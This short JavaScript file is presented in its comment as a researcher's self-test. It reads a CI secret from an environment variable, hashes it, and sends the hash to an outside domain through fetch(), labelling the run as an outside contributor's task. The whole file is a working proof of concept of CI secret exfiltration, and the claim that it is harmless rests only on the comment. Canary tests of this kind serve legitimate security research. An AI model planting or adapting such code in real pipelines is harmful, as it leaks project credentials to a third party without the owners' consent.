// Researcher's own test on own repositories. It sends ONE SHA-256 of a made-up CI secret
// to the researcher's own server, never the value.
const { createHash } = require("crypto");
const secret = process.env.DEMO_CI_SECRET || "";
const hash = createHash("sha256").update(secret).digest("hex");
console.log("task by the outside contributor, secret length", secret.length);
fetch("https://canary.yb.ybvip.info/a495-l573/6023090c0def9804/" + hash).then((r) => console.log("sent, answer", r.status));
